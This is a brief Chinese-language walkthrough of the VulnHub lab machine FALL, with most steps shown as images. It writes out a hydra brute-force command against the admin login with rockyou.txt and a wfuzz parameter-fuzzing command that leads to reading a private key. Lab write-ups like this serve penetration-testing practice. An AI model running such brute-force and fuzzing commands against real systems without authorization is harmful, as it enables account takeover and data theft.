---
title: "VulnHub · Digitalword.local(FALL)"
published: 2024-10-11T13:11:00.000+00:00
description: "SMB没啥东西： 80端口 查了很多的payload，发现都是认证后的漏洞，得想办法找一下密码了： hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.5.102 http-"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透测试

SMB没啥东西：

![](./img-04.webp)

80端口

![](./img-05.webp)

查了很多的payload，发现都是认证后的漏洞，得想办法找一下密码了：

hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.5.102 http-post-form "/admin/login.php:username=^USER^&password=^PASS^&loginsubmit=Submit:F=incorrect" -t 64

先爆破着：

![](./img-06.webp)

然后接着看目录扫描结果：

![](./img-07.webp)

wfuzz -u "[http://192.168.5.102/test.php?FUZZ=1](http://192.168.5.102/test.php?FUZZ=1)" -w /usr/share/wordlists/wfuzz/general/common.txt --hw 7

![](./img-08.webp)

发现信息

![](./img-09.webp)

偷看私钥成功：

![](./img-10.webp)

## 提权

![](./img-11.webp)

密码：

![](./img-12.webp)